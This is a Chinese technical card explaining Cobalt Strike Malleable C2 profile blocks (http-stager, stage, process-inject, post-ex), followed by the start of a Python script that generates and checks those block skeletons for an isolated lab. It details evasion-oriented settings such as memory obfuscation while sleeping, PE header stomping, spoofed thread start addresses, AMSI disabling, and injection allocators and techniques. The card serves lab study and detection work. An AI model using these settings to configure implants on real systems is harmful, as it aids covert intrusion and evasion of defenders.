# Cobalt Strike Malleable C2 的注入与后渗透块（R-C2X-90）
语言/运行时：Python 3.11+（仅标准库；生成并静态校验 Malleable C2 Profile 块骨架，不调用 Cobalt Strike） ｜ 平台与架构：Cobalt Strike teamserver（自有许可副本，Linux/Windows）+ Windows 植入体（x86/x64） ｜ 依赖与版本：Cobalt Strike 4.x（以自有许可版本实际支持为准）、`c2lint`（随许可副本提供）、Python 3.11+（`json`/`re`/`sys`/`dataclasses`/`pathlib`/`string`） ｜ 前提与权限：仅使用自有许可副本或公开模板改写；仅本地隔离靶场与回环/私网，不写破解、盗版或绕过许可的步骤，不针对真实目标；不需要管理员权限 ｜ 动作：四层读取配置与五个占位符 → 校验 URI、`spawnto` 路径、分配器与布尔值 → 渲染 `http-stager`、`stage`、`process-inject`、`post-ex` 块骨架 → 轻量词法、结构与键名检查 → 输出 profile 文本并用授权副本 `c2lint` 校验 ｜ 占位符：`<CONFIG_FILE>`、`<LOG_LEVEL>`、`<STAGER_URI_X86>`、`<STAGER_URI_X64>`、`<SPAWNTO_EXE>`、`<ALLOCATOR>`、`<SLEEP_MASK>` ｜ 证据状态：文档核对

## 用途与边界

本卡对应 [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md) 的需求行 R-C2X-90，交付 Cobalt Strike Malleable C2 profile 中控制**分阶段下载、Beacon 内存加载、注入内容与后渗透作业**的四个配置块：`http-stager`（`set uri_x86`/`set uri_x64`、`client`/`server`）、`stage`（`sleep_mask`、`userwx`、`cleanup`、`obfuscate`、`stomppe`、`compile_time`、`stringw`）、`process-inject`（`allocator`、`min_alloc`、`startrwx`、`userwx`、`transform-x86`/`transform-x64`、`execute`）与 `post-ex`（`spawnto_x86`/`spawnto_x64`、`obfuscate`、`smartinject`、`amsi_disable`、`keylogger`、`thread_hint`）。HTTP Beacon 的 `http-get`/`http-post`、全局 `sleeptime`/`jitter` 与 `http-config` 属于 [MalleableHTTP块.md](MalleableHTTP块.md)（R-C2X-13），DNS/SMB/TCP/SSH 传输块属于 R-C2X-91，本卡不重复展开。

本卡提供一份 `profile_inject_builder.py`（Python 3.11+，仅标准库）与它生成的 profile 块骨架：脚本按 D02 四层优先级读取占位符，把模板中的 `$stager_uri_x86` 等模板变量替换成靶场值，做轻量结构/键名检查，并把 profile 文本输出到标准输出；**它不是 `c2lint` 的替代品**，不加载 teamserver、不生成 payload、不执行 profile。用于帮助防守方与学习者在隔离靶场复现「staging 下载、内存加密期、子进程链、注入入口线程起始地址」四类配置派生行为，并对照检测观测。

安全与许可边界：

- Cobalt Strike 是商业软件，运行 teamserver、Beacon 与随附 `c2lint` 需要有效许可。本卡不提供破解、盗版、许可文件或绕过许可的步骤，也不复制、分发其二进制、`c2lint` 或完整商业 profile。
- 块骨架为本卡原创，依据公开语法说明与库内归档的 4.9 风格公开 profile（`jquery-c2.4.9.profile`、`MalleableExplained.md`）整理，不是官方完整模板；也可改用公开模板改写，但须遵守原模板许可并核对版本。
- 仅用于已授权隔离靶场或自有测试主机。示例中的 `127.0.0.1`、`/api/v1/stage/x86`、`%windir%\system32\rundll32.exe`、`NtMapViewOfSection` 等为靶场或占位默认值；不写真实 C2 地址、域名、令牌、凭据与密钥，不针对真实目标。
- profile 只改变 teamserver/Beacon 的配置与生成物外观，不改变 Beacon 的任务执行逻辑；配置层特征只是检测观测的一部分，不能据此声称绕过检测。

配置注入、JSON Lines 日志与退出码按 [代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）；卡头、代码单元分段与收尾四节按 [数据契约](../../../../../项目文档/数据契约.md)「代码卡」；写法与注释按 [写作规范](../../../../../项目文档/写作规范.md)。本卡为静态撰写与文档核对，**本机没有授权的 Cobalt Strike 副本，`c2lint` 未运行；辅助脚本未运行、未采集实机事件或流量**，证据状态为 `文档核对`，不写成 `靶场实测`。

### 调用链关键约定与易错点

1. **四个块的生效位置与顺序**。`http-stager` 只控制分阶段下载：stager 按目标架构选 `uri_x86` 或 `uri_x64` 发 GET 请求，`server.output` 的 `prepend`/`append` 包裹 stage 字节后由 stager 剥离；`stage` 控制下载/投放后的 Beacon Reflective DLL 如何分配、改写与加载进内存；`process-inject` 控制 Beacon 后续注入到本进程或远程进程的内容分配、页权限、前后缀和入口技术；`post-ex` 控制 `execute-assembly`、`powerpick`、`psinject`、键记等后渗透作业派生的目标进程、DLL 安置与线程起始地址。teamserver 启动时加载 profile 或监听器创建时指定变体，配置错误会先在 `c2lint` 或加载时暴露，而不是等 Beacon 回连才报。

2. **`http-stager` 与 `host_stage` 联动**。`host_stage` 为顶层全局选项，只有设为 `"true"` 时 teamserver 才为 HTTP/HTTPS/DNS stager 托管 stage；本卡骨架为演示 staging 设为 `"true"`，公开资料（`jquery-c2.4.9.profile:260`、`MalleableExplained.md:112`）建议生产改用 stageless 并设 `"false"`，以减小 staging 带来的流量暴露。`set uri_x86`、`set uri_x64` 接受以 `/` 开头的路径（可空格分隔多个，Beacon 按主机固定选一个）；`client` 支持 `header`/`parameter`；`server` 支持 `header` 与 `output`，`output` 只使用 `prepend`/`append`/`print`，**不支持** `mask`/`base64`/`base64url` 等数据变换语言。`http-stager` 只用于 staging 下载，不承载 Beacon 任务；后续任务仍走 `http-get`/`http-post`（R-C2X-13）。`Referer`/`Host` 等头仅在需要时按官方文档补充，不写真实域名。

3. **`stage` 是内存加载块，不是二进制替换块**。`set sleep_mask "true"`（CS 3.12+）让 Beacon 在 HTTP 睡眠或 SMB/TCP 等待前混淆自身内存（“Obfuscate and Sleep”）；`set userwx "false"` 表示最终内存页为 RX 而非 RWX；`set cleanup "true"` 让 ReflectiveLoader 尝试释放初始化它的 rDLL 包内存；`set obfuscate "true"` 混淆导入表、覆盖未用头并在无头内存复制（CS 4.2 起还混淆 `.text`）；`set stomppe "true"` 让加载器在加载后抹掉 `MZ`/`PE`/`e_lfanew`；`set compile_time` 伪造 PE 头时间戳；`stringw "..."` 按公开 profile 注释是**向 DLL 写入一个字符串**（Add this string to the DLL），不是替换；真正做字符串替换/删除的是 `transform-x86`/`transform-x64` 里的 `strrep`，同一块还支持 `prepend`/`append` 的十六进制字节前后缀。`stage` 自己的 `allocator` 可选 `HeapAlloc`/`MapViewOfFile`/`VirtualAlloc`，与 `process-inject` 的分配器取值不同，不要混用。

4. **`process-inject` 的分配、权限与入口顺序**。`set allocator` 在公开 profile 注释中为 `VirtualAllocEx` 或 `NtMapViewOfSection`（后者仅同架构注入，跨架构始终使用 `VirtualAllocEx`）；`min_alloc` 为最小分配字节数（默认 4096，公开示例常用 17500）；`startrwx` 控制初始权限（`false` = RW，`true` = RWX），`userwx` 控制最终权限（`false` = RX，`true` = RWX），两者都设 `"false"` 才能形成「先 RW 写入、后 RX 执行」的窗口；`transform-x86`/`transform-x64` 在该块只支持 `prepend`/`append`，**不支持 `strrep`**。`execute` 块按书写顺序逐项尝试，不适用的技术会跳过并在失败时换下一个；公开资料列出的技术有 `CreateThread`（仅当前进程/自注入）、`CreateRemoteThread`（不跨会话，触发 Sysmon 8）、`NtQueueApcThread`/`NtQueueApcThread-s`（`-s` 为挂起进程的 Early Bird，post-ex 作业常用）、`SetThreadContext`（仅挂起进程）、`RtlCreateUserThread`（支持跨架构/跨会话，x86→x64 时使用 RWX 桩并行触发 Sysmon 8）。`CreateThread "ntdll.dll!RtlUserThreadStart+0x17";` 的字符串是伪装线程起始地址的 `module!function+0x##` 形式；公开 profile 也出现 `ntdll!RtlUserThreadStart+0x42`（模块名疑似不带 `.dll`、偏移随系统与版本变化），所以本卡骨架采用清单行写法，同时把模块名/偏移列为需用许可版本 `c2lint` 与目标系统核对的项；校验不接受时先退回无参 `CreateThread;` 排查。

5. **`post-ex` 的键名与清单行简写不一致**。按库内 `jquery-c2.4.9.profile` 与 `MalleableExplained.md` 核对，清单行与公开材料的键名对应关系如下；本卡骨架采用可校验的一列，脚本对明显错误拼写报错或警告，最终以授权版本随附文档与 `c2lint` 为准：

| 清单行/简写 | 公开 profile 与说明中的写法 | 本卡处理 |
| --- | --- | --- |
| `set smart_inject` | `set smartinject "true";`（`post-ex` 与 `stage` 均用无下划线键名） | 骨架用 `smartinject`；脚本对 `smart_inject` 报 `ERROR` 并提示官方键名 |
| `set thread_hint` | 清单行与 threatexpress README 4.2 变更记作 `thread_hint`；`jquery-c2.4.9.profile:359` 与 `MalleableExplained.md:256` 示例写作 `threadhint` | 骨架用 `thread_hint`；脚本接受两种写法，遇 `threadhint` 给 `WARN` 提示对照 `c2lint` |
| `stringw` 字符串替换 | `stringw "..."` 注释为 Add this string to the DLL；替换/删除字符串用 `transform-x86`/`transform-x64` 的 `strrep` | 骨架保留 `stringw` 与一个注释掉的 `strrep` 示例，并在解析中区分 |
| `amsi_disable` | `jquery-c2.4.9.profile` 保留 `set amsi_disable "true";`；threatexpress README 4.0 变更记有移除 `amsi_disable` 等弃用特性 | 骨架保留该行并注明部分版本弃用；`c2lint` 报未知/弃用时注释掉该行并重跑 |
| `post-ex` 的 `cleanup` | `MalleableExplained.md` 4.9 更新：`post-ex.cleanup` 在 post-ex DLL 加载后清理 post-ex UDRL 内存；与 `stage.cleanup` 名字相同、位置不同 | 骨架以注释给出可选 `# set cleanup "true";`，按 CS 4.9+ 版本启用 |

   `spawnto_x86`/`spawnto_x64` 的路径最长 63 字符，公开资料建议避开 `csrss.exe`、`logoff.exe`、`rdpinit.exe`、`bootim.exe`、`smss.exe`、`userinit.exe`、`sppsvc.exe` 等敏感进程，并选择无需 UAC 的普通可执行文件；本卡占位默认 `%windir%\system32\rundll32.exe` 仅作隔离靶场骨架，x86 在真实环境常按位数使用 `%windir%\syswow64\...`，实际填写时用同一占位符的值替换两处注释已说明。`keylogger` 取 `GetAsyncKeyState`（默认）或 `SetWindowsHookEx`；`thread_hint` 形式为 `module!function+0x##`，让多线程 post-ex DLL 以伪装起始地址创建线程。

6. **JSON 转义与 profile 转义是两层**。JSON 配置里的 `spawnto_exe` 要写成 `"%windir%\\system32\\rundll32.exe"`（JSON 中双反斜杠表示一个反斜杠），而写进 profile 字符串时又需要写成 `"%windir%\\system32\\rundll32.exe"` 或 `\\` 转义形式；脚本先读取配置的逻辑值，再在渲染时用 `escape_profile_string` 把 `\` 与 `"` 转义成 profile 字符串形式，避免把单个反斜杠写进 profile 造成非法转义或路径被吞。URI 占位符不接受查询串 `?`、片段 `#`、空格、连续 `//` 与非 `/` 开头；五个占位符渲染后若仍有 `<...>` 残留按校验失败退出 3。

7. **`c2lint` 是唯一权威校验，脚本只做结构检查**。授权副本目录执行 `./c2lint <profile>`（Windows 副本常见 `c2lint.bat`）；它解析 profile、生成模拟事务并打印 `[+]` 通过、`[!]`/`[OPSEC]` 警告、`[-]` 错误，不同 4.x 版本文本与检查项有差异。脚本只查花括号/分号/引号/转义、已知块与键名、取值范围和 `http-stager` 输出终止语句，不检查编译后体积、`transform` 长度、teamserver 内存行为，也不能验证注入技术在目标系统是否成功。`c2lint` 报错、teamserver 拒绝加载或出现未知键时，修正 profile 或按许可版本文档调整，不修改、不绕过 `c2lint`。

8. **失败分支口径**。脚本不联网、不写文件：参数/枚举/格式/长度错误按 `E_ARG` 退出 1；JSON 语法、BOM、非 UTF-8、重复键、顶层非对象、超过 1 MiB、字段类型不符或渲染后结构错误按 `E_JSON`/`E_VERIFY` 退出 3；配置文件读取权限被拒按 `E_PERM` 退出 4；未预期内部异常按 `E_INTERNAL` 退出 2。`c2lint` 失败不归脚本退出码，按输出行处理后重跑；`c2lint` 只在本地生成模拟事务，不启动 teamserver、不发起真实回连。

## 配置、占位符与日志

占位符按 [公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）第 2 节取值与四层合并：`命令行参数 > CSKF_* 环境变量 > JSON 字段 > 编译期默认值`。本卡只列用到的项：`<CONFIG_FILE>`、`<LOG_LEVEL>` 为 D02 固定表项；`<STAGER_URI_X86>`、`<STAGER_URI_X64>`、`<SPAWNTO_EXE>`、`<ALLOCATOR>`、`<SLEEP_MASK>` 为 R-C2X-90 清单行要求的本卡补充项，沿用 D02 尖括号命名与 JSON 小写下划线、环境变量 `CSKF_` 前缀规则（若晋升为公共占位符，需同步 D02 与 D18 术语表，本卡不改公共文件）。脚本中的模板变量 `$stager_uri_x86` 等仅用于渲染前占位，渲染后即被替换。

| 占位符 | 类型与默认值 | JSON 字段 | 环境变量 | 默认常量/命令行 | 本卡用途 |
| --- | --- | --- | --- | --- | --- |
| `<CONFIG_FILE>` | path，默认 `./cskf.json`；`--config` > `CSKF_CONFIG` > 默认；显式指定但不存在退出 1 | —（入口，不在 JSON 内） | `CSKF_CONFIG` | `DEFAULT_CONFIG_FILE` / `--config` | JSON 配置文件路径；≤1 MiB、UTF-8 无 BOM、顶层须为对象 |
| `<LOG_LEVEL>` | enum，默认 `INFO`；`DEBUG`/`INFO`/`WARN`/`ERROR`（D02 2.4） | `log_level` | `CSKF_LOG_LEVEL` | `DEFAULT_LOG_LEVEL` / `--log-level` | JSON Lines 日志过滤阈值 |
| `<STAGER_URI_X86>` | string，默认 `/api/v1/stage/x86`（本卡补充；`/` 开头，`[A-Za-z0-9._~/-]`，1–256 字符，不含 `?`/`#`/空格/`//`） | `stager_uri_x86` | `CSKF_STAGER_URI_X86` | `DEFAULT_STAGER_URI_X86` / `--stager-uri-x86` | `http-stager` 的 `set uri_x86`，x86 stager 下载路径 |
| `<STAGER_URI_X64>` | string，默认 `/api/v1/stage/x64`（同 URI 约束） | `stager_uri_x64` | `CSKF_STAGER_URI_X64` | `DEFAULT_STAGER_URI_X64` / `--stager-uri-x64` | `http-stager` 的 `set uri_x64`，x64 stager 下载路径 |
| `<SPAWNTO_EXE>` | string，默认 `%windir%\system32\rundll32.exe`（本卡补充；≤63 字符，含 `.exe`，不含 `"`、`;`、`{`、`}`、`#` 与控制字符） | `spawnto_exe` | `CSKF_SPAWNTO_EXE` | `DEFAULT_SPAWNTO_EXE` / `--spawnto-exe` | `post-ex` 的 `spawnto_x86` 与 `spawnto_x64` 目标进程路径 |
| `<ALLOCATOR>` | enum，默认 `NtMapViewOfSection`（本卡补充；允许 `VirtualAllocEx`、`NtMapViewOfSection`） | `allocator` | `CSKF_ALLOCATOR` | `DEFAULT_ALLOCATOR` / `--allocator` | `process-inject` 的 `set allocator`，远程内存分配方式 |
| `<SLEEP_MASK>` | bool，默认 `true`（本卡补充；JSON 须布尔，环境变量/命令行取 `true`/`false`） | `sleep_mask` | `CSKF_SLEEP_MASK` | `DEFAULT_SLEEP_MASK` / `--sleep-mask` | `stage` 的 `set sleep_mask`，睡眠期内存混淆开关 |

合并与校验规则：默认 `./cskf.json` 不存在时跳过文件层并记 `config.missing` `WARN`；显式 `--config`/`CSKF_CONFIG` 不存在退出 1（`E_ARG`），读取被拒退出 4（`E_PERM`）；JSON 语法错误、BOM、非 UTF-8、重复键、空文件、顶层非对象或超 1 MiB 退出 3（`E_JSON`）；字段类型不符（如 `sleep_mask` 在 JSON 中不是布尔、字符串字段为数字）或环境变量布尔解析失败退出 3（`E_VERIFY`）；`log_level`/`allocator` 非枚举、URI 格式非法、`spawnto_exe` 为空或超过 63 字符、命令行 `--sleep-mask` 非法退出 1（`E_ARG`）；未知 JSON 字段忽略并记一次 `config.unknown_fields` `WARN`，不打印字段值。

隔离靶场 `cskf.json` 示例（仅本卡字段；`spawnto_exe` 在 JSON 中用双反斜杠表示一个反斜杠，脚本渲染时再按 profile 字符串规则转义）：

```json
{
  "log_level": "INFO",
  "stager_uri_x86": "/api/v1/stage/x86",
  "stager_uri_x64": "/api/v1/stage/x64",
  "spawnto_exe": "%windir%\\system32\\rundll32.exe",
  "allocator": "NtMapViewOfSection",
  "sleep_mask": true
}
```
条件：仅在隔离靶场临时目录使用；不含真实域名、地址、令牌、凭据与第三方软件路径；测试后删除，不提交入库；可用 `jq -e . cskf.json >/dev/null` 校验语法。
检测/噪声：读取配置文件不产生网络或 system 改动；`config.loaded` 只记合并后的日志级别、分配器、`sleep_mask` 与长度计数，不打印配置全文、真实路径与任何凭据。

`stderr` 日志按 D02 第 4 节输出 JSON Lines（UTF-8 无 BOM，每行一个完整 JSON 对象，单条 ≤4 KiB）：固定字段 `ts`（RFC 3339 UTC 毫秒带 `Z`）、`level`、`component`（固定 `c2-profile`）、`event`、`session_id`（空串）、`task_id`（空串）、`rc`（0–4）、`msg`（单行 ≤256 字符）；可选字段 `err`、`bytes`、`duration_ms`，不新增扩展字段。事件名：`config.missing`、`config.unknown_fields`、`config.same_stager_uri`、`config.loaded`、`profile.render`、`profile.verify`、`profile.warn`、`profile.emit`、`selftest.begin`、`selftest.ok`、`selftest.failed`、`fatal`。

一条虚构的成功流程日志示例（时间戳、字节数为示意值，不是实测输出）：

```jsonl
{"ts":"2026-12-23T08:00:00.100Z","level":"INFO","component":"c2-profile","event":"config.loaded","session_id":"","task_id":"","rc":0,"msg":"config resolved: log_level=INFO allocator=NtMapViewOfSection sleep_mask=true uri_count=2 spawnto_chars=34"}
{"ts":"2026-12-23T08:00:00.105Z","level":"INFO","component":"c2-profile","event":"profile.render","session_id":"","task_id":"","rc":0,"msg":"profile skeleton rendered","bytes":2760}
{"ts":"2026-12-23T08:00:00.110Z","level":"INFO","component":"c2-profile","event":"profile.verify","session_id":"","task_id":"","rc":0,"msg":"structure checks passed: errors=0 warnings=0"}
{"ts":"2026-12-23T08:00:00.115Z","level":"INFO","component":"c2-profile","event":"profile.emit","session_id":"","task_id":"","rc":0,"msg":"profile written to stdout","bytes":2760}
```
条件：仅在已授权隔离靶场运行；`stderr` 由调用方重定向到仅当前用户可读写的受控文件，用完删除，不提交入库；每行可用 `jq -c .` 校验。
检测/噪声：日志为本脚本自产记录，不是系统遥测；`msg` 只含阶段、计数与结果，不含配置原文、真实地址、载荷字节或凭据。

| 退出码 | 短码 | 触发场景（本卡脚本实际返回） |
| --- | --- | --- |
| 0 | `E_OK` | `--help`；`--selftest` 内置自检通过；配置合并、骨架渲染与结构检查无错误；`--emit-profile` 成功输出 profile |
| 1 | `E_ARG` | 未知参数或缺值；显式 `--config`/`CSKF_CONFIG` 不存在；`log_level`/`allocator` 非枚举；URI 不以 `/` 开头或含非法字符；`spawnto_exe` 为空、超 63 字符或不含 `.exe`；命令行 `--sleep-mask` 非布尔字面量 |
| 2 | `E_INTERNAL` | 未预期内部异常（不联网，不产生 `E_NET`/`E_TIMEOUT`） |
| 3 | `E_JSON` / `E_VERIFY` | JSON 语法错误、BOM、非 UTF-8、重复键、空文件、顶层非对象、超 1 MiB（`E_JSON`）；字段类型不符、环境变量布尔解析失败、模板替换失败、渲染结果花括号/分号/引号错误、块或键名检查失败、自检失败（`E_VERIFY`） |
| 4 | `E_PERM` | 配置文件读取被权限拒绝 |

构建：`python -m py_compile profile_inject_builder.py`（Python 3.11+，仅标准库；不提交 `.pyc` 与任何 profile 替换副本）。

校验：`python profile_inject_builder.py --selftest && jq -e . cskf.json >/dev/null && python profile_inject_builder.py --config cskf.json --emit-profile > "$work/inject-post.profile"`（在自有许可的 Cobalt Strike 4.x 目录再执行 `./c2lint "$work/inject-post.profile"`；`c2lint` 随许可副本提供，本机未运行；`$work` 为系统临时目录，结束后删除）。

## 代码单元

辅助脚本按职责分为 14 段，下方每段依次给出解析、代码块与 `条件：`/`检测/噪声：` 两行；各段按源码顺序拼合（去掉各块首行段标注注释）即得 `profile_inject_builder.py`。模板中的 `$stager_uri_x86`、`$stager_uri_x64`、`$spawnto_exe`、`$allocator`、`$sleep_mask` 分别对应卡头占位符 `<STAGER_URI_X86>`、`<STAGER_URI_X64>`、`<SPAWNTO_EXE>`、`<ALLOCATOR>`、`<SLEEP_MASK>`，由 `render_profile` 在渲染时替换；源码常量不写真实地址、令牌、凭据与密钥。

### 1. 文件头、导入、常量与错误类型

本段给出脚本的用途与边界说明、标准库导入、D02 退出码与默认值常量、URI/占位符正则、允许的分配器集合以及统一的 `CardError` 异常类型。所有默认值只用于本机回环或隔离靶场，运行期由四层配置覆盖。

```python
# profile_inject_builder.py 第 1/14 段：文件头、导入、常量与错误类型
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Malleable C2 注入与后渗透块骨架生成与静态检查（R-C2X-90 自带辅助脚本，不是 Cobalt Strike 官方 c2lint）。

用途：按 R-C2X-D02 四层配置读取占位符，生成只含 http-stager、stage、process-inject、post-ex
      四个块骨架的 Malleable C2 Profile 文本，并对生成结果做轻量词法、块结构与键名检查。
边界：只读本地配置，不联网、不加载 Cobalt Strike、不执行 profile、不生成或投放任何载荷；
      不能替代授权副本随附的 c2lint，也不判断注入/内存行为在目标系统上的运行时效果。
输入：--config/CSKF_CONFIG（JSON）、CSKF_* 环境变量、命令行参数与内置靶场默认值。
输出：stderr 上 JSON Lines 日志（D02 第 4 节）；--emit-profile 时向 stdout 输出替换后的 profile 文本。
退出码（沿用 R-C2X-D02 第 5 节）：0 成功（E_OK）；1 参数或格式错误（E_ARG）；2 未预期内部错误（E_INTERNAL）；
      3 配置 JSON 或结构校验失败（E_JSON/E_VERIFY）；4 配置读取权限被拒（E_PERM）。
用法：python profile_inject_builder.py [--config <CONFIG_FILE>] [--log-level <LOG_LEVEL>]
      [--stager-uri-x86 <STAGER_URI_X86>] [--stager-uri-x64 <STAGER_URI_X64>]
      [--spawnto-exe <SPAWNTO_EXE>] [--allocator <ALLOCATOR>] [--sleep-mask true|false]
      [--emit-profile] [--selftest] [--help]
"""
from __future__ import annotations

import json
import os
import re
import sys
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from string import Template

# 退出码沿用 D02 第 5.1 节：0 成功、1 参数错误、2 内部/网络错误、3 校验失败、4 权限不足。
EXIT_OK = 0
EXIT_ARG = 1
EXIT_INTERNAL = 2
EXIT_VERIFY = 3
EXIT_PERM = 4

# 日志 component 必须是小写短名，本卡脚本统一使用 c2-profile。
COMPONENT = "c2-profile"
USAGE = (
    "用法: python profile_inject_builder.py [--config <CONFIG_FILE>] [--log-level <LOG_LEVEL>] "
    "[--stager-uri-x86 <STAGER_URI_X86>] [--stager-uri-x64 <STAGER_URI_X64>] "
    "[--spawnto-exe <SPAWNTO_EXE>] [--allocator <ALLOCATOR>] [--sleep-mask true|false] "
    "[--emit-profile] [--selftest] [--help]"
)

# D02 固定入口与日志默认值；默认值只用于单机隔离靶场。
DEFAULT_CONFIG_FILE = "./cskf.json"
DEFAULT_LOG_LEVEL = "INFO"
# 本卡补充占位符的隔离靶场默认值：URI 满足 D02 路径字符集，spawnto 为普通 Windows 工具路径。
DEFAULT_STAGER_URI_X86 = "/api/v1/stage/x86"
DEFAULT_STAGER_URI_X64 = "/api/v1/stage/x64"
DEFAULT_SPAWNTO_EXE = r"%windir%\system32\rundll32.exe"
DEFAULT_ALLOCATOR = "NtMapViewOfSection"
DEFAULT_SLEEP_MASK = True
# D02 配置上限 1 MiB；公开资料注明 spawnto 只能 63 字符，超过会被 c2lint 或加载阶段拒绝。
MAX_CONFIG_BYTES = 1048576
MAX_SPAWNTO_CHARS = 63

# 日志级别按 DEBUG < INFO < WARN < ERROR 过滤，与 D02 第 4 节一致。
LOG_LEVELS = ("DEBUG", "INFO", "WARN", "ERROR")
# process-inject 的 allocator 公开取值：VirtualAllocEx 或 NtMapViewOfSection（后者仅同架构）。
ALLOWED_ALLOCATORS = ("VirtualAllocEx", "NtMapViewOfSection")
# URI 规则沿用 D02 2.2：以 / 开头，仅 [A-Za-z0-9._~/-]，长度 1–256，不含 ?、#、空格与连续 //。
URI_RE = re.compile(r"^/[A-Za-z0-9._~/-]{0,255}$")
# 残留占位符扫描：尖括号加大写字母/数字/下划线，渲染后不应再出现。
PLACEHOLDER_RE = re.compile(r"<[A-Z][A-Z0-9_]*>")
# execute/thread_hint 的线程起始地址写法：module!function 或 module!function+0xHEX。
THREAD_START_RE = re.compile(r"^[A-Za-z0-9_.-]+![A-Za-z0-9_]+(?:\+0x[0-9A-Fa-f]+)?$")
# compile_time 采用公开 profile 的 "DD Mon YYYY HH:MM:SS" 形式，不复制第三方软件时间戳。
COMPILE_TIME_RE = re.compile(r"^[0-9]{1,2} [A-Z][a-z]{2} [0-9]{4} [0-9]{2}:[0-9]{2}:[0-9]{2}$")


class CardError(Exception):
    """携带 D02 退出码与短码的受控错误；由 main 统一写 fatal 日志并返回对应退出码。

    输入：code 为 0–4 的退出码分类，short 为 E_* 短码，detail 为单行中文/英文原因。
    输出：异常对象；str() 返回 "short: detail" 便于日志 err 字段直接使用。
    失败分支：不在此处退出进程，调用方决定是在配置阶段还是渲染/校验阶段抛出。
    """

    def __init__(self, code: int, short: str, detail: str) -> None:
        super().__init__(f"{short}: {detail}")
        self.code = int(code)
        self.short = short
        self.detail = detail

    def __str__(self) -> str:
        # 固定以 "短码: 说明" 形式供日志 err 字段使用，不包含换行。
        return f"{self.short}: {self.detail}"
```
条件：Python 3.11+ 标准库；只定义常量、正则与异常类，不读文件、不联网、不调用 Cobalt Strike。
检测/噪声：无独立行为，随主流程（配置解析、渲染与校验）触发；不产生系统遥测，不写磁盘。

### 2. 配置结构、占位符校验与 profile 字符串转义

本段定义命令行选项 `Options` 与合并后配置 `ProfileConfig` 两个数据类，并给出五个占位符的逻辑校验、布尔字面量解析和 profile 字符串转义。URI、`spawnto_exe`、`allocator` 逻辑错误抛 `E_ARG`；类型与布尔解析失败按 `E_VERIFY` 处理。

```python
# profile_inject_builder.py 第 2/14 段：配置结构、占位符校验与 profile 字符串转义
@dataclass
class Options:
    """命令行层选项；字段为 None 表示该层未提供值，由合并函数回退到环境变量、JSON 或默认值。"""

    config_path: str | None = None
    log_level: str | None = None
    stager_uri_x86: str | None = None
    stager_uri_x64: str | None = None
    spawnto_exe: str | None = None
    allocator: str | None = None
    sleep_mask: str | None = None
    emit_profile: bool = False
    selftest: bool = False
    help: bool = False


@dataclass
class ProfileConfig:
    """合并四层后的最终配置；字段名与 JSON 字段小写下划线一一对应。"""

    log_level: str = DEFAULT_LOG_LEVEL
    stager_uri_x86: str = DEFAULT_STAGER_URI_X86
    stager_uri_x64: str = DEFAULT_STAGER_URI_X64
    spawnto_exe: str = DEFAULT_SPAWNTO_EXE
    allocator: str = DEFAULT_ALLOCATOR
    sleep_mask: bool = DEFAULT_SLEEP_MASK


def validate_log_level(value: str) -> str:
    """校验日志级别枚举；返回原值，非法值抛 E_ARG（退出码 1）。"""
    if value not in LOG_LEVELS:
        raise CardError(EXIT_ARG, "E_ARG", f"log_level must be one of {', '.join(LOG_LEVELS)}, got {value!r}")
    return value


def validate_uri(name: str, value: str) -> str:
    """按 D02 URI 规则校验 stager 路径；返回原值，格式非法抛 E_ARG。"""
    # 先拦占位符残留：带 <...> 的值会被当成字面路径写进 profile，必须替换为靶场值。
    if PLACEHOLDER_RE.search(value):
        raise CardError(EXIT_ARG, "E_ARG", f"{name} still contains a placeholder; replace it with a lab URI")
    # 规则一：必须以单个 / 开头，不能为空，也不能超过 256 字符。
    if not value.startswith("/") or len(value) < 1 or len(value) > 256:
        raise CardError(EXIT_ARG, "E_ARG", f"{name} must start with '/' and be 1-256 chars, got {value!r}")
    # 规则二：拒绝查询串、片段、空格与连续 //，这些会破坏 stager 路径匹配。
    if "?" in value or "#" in value or " " in value or "//" in value:
        raise CardError(EXIT_ARG, "E_ARG", f"{name} must not contain '?', '#', spaces or '//': {value!r}")
    # 规则三：只允许 D02 规定的路径字符集合。
    if not URI_RE.fullmatch(value):
        raise CardError(EXIT_ARG, "E_ARG", f"{name} contains characters outside [A-Za-z0-9._~/-]: {value!r}")
    return value


def validate_spawnto(value: str) -> str:
    """校验 post-ex 目标进程字符串；返回原值，空值/超长/危险字符/非 .exe 抛 E_ARG。"""
    # spawnto 为空时 post-ex 作业无法启动，直接按参数错误处理。
    if not value.strip():
        raise CardError(EXIT_ARG, "E_ARG", "spawnto_exe must not be empty")
    # 公开资料注明 spawnto 只能 63 字符；超长在 c2lint/加载阶段会失败。
    if len(value) > MAX_SPAWNTO_CHARS:
        raise CardError(EXIT_ARG, "E_ARG", f"spawnto_exe exceeds {MAX_SPAWNTO_CHARS} chars (got {len(value)})")
    # 拒绝控制字符和会破坏 profile 字符串/语句结构的字符；参数部分允许空格。
    if any(ch in value for ch in ('"', ";", "{", "}", "#", "\n", "\r", "\t")) or any(ord(ch) < 0x20 for ch in value):
        raise CardError(EXIT_ARG, "E_ARG", "spawnto_exe contains characters unsafe for a profile string")
    # 必须指向可执行文件；允许在 .exe 后带参数（如 " -k netsvcs"），只检查包含 .exe。
    if ".exe" not in value.lower():
        raise CardError(EXIT_ARG, "E_ARG", f"spawnto_exe must name an .exe target, got {value!r}")
    return value


def validate_allocator(value: str) -> str:
    """校验 process-inject 分配器枚举；返回原值，未知取值抛 E_ARG（以许可版本文档为准）。"""
    if value not in ALLOWED_ALLOCATORS:
        raise CardError(EXIT_ARG, "E_ARG", f"allocator must be one of {', '.join(ALLOWED_ALLOCATORS)}, got {value!r}")
    return value


def parse_bool_text(text: str) -> bool | None:
    """把环境变量/命令行/默认值的布尔字面量转为 bool；无法识别返回 None 由调用方定退出码。"""
    low = text.strip().lower()
    # 接受 true/false 及其常见等价写法；JSON 层另行要求原生布尔类型。
    if low in ("true", "1", "yes", "on"):
        return True
    if low in ("false", "0", "no", "off"):
        return False
    return None


def escape_profile_string(value: str) -> str:
    """把逻辑字符串转成 profile 双引号字符串内部形式：先转义反斜杠，再转义双引号。"""
    # 顺序不能颠倒：否则 \\" 会被二次转义；这里用于 spawnto_exe 的 Windows 路径。
    return value.replace("\\", "\\\\").replace('"', '\\"')
```
条件：输入为四层合并得到的字符串/布尔值；Python 3.11+；不读取文件，不联网；失败时以 `CardError` 携带 D02 退出码。
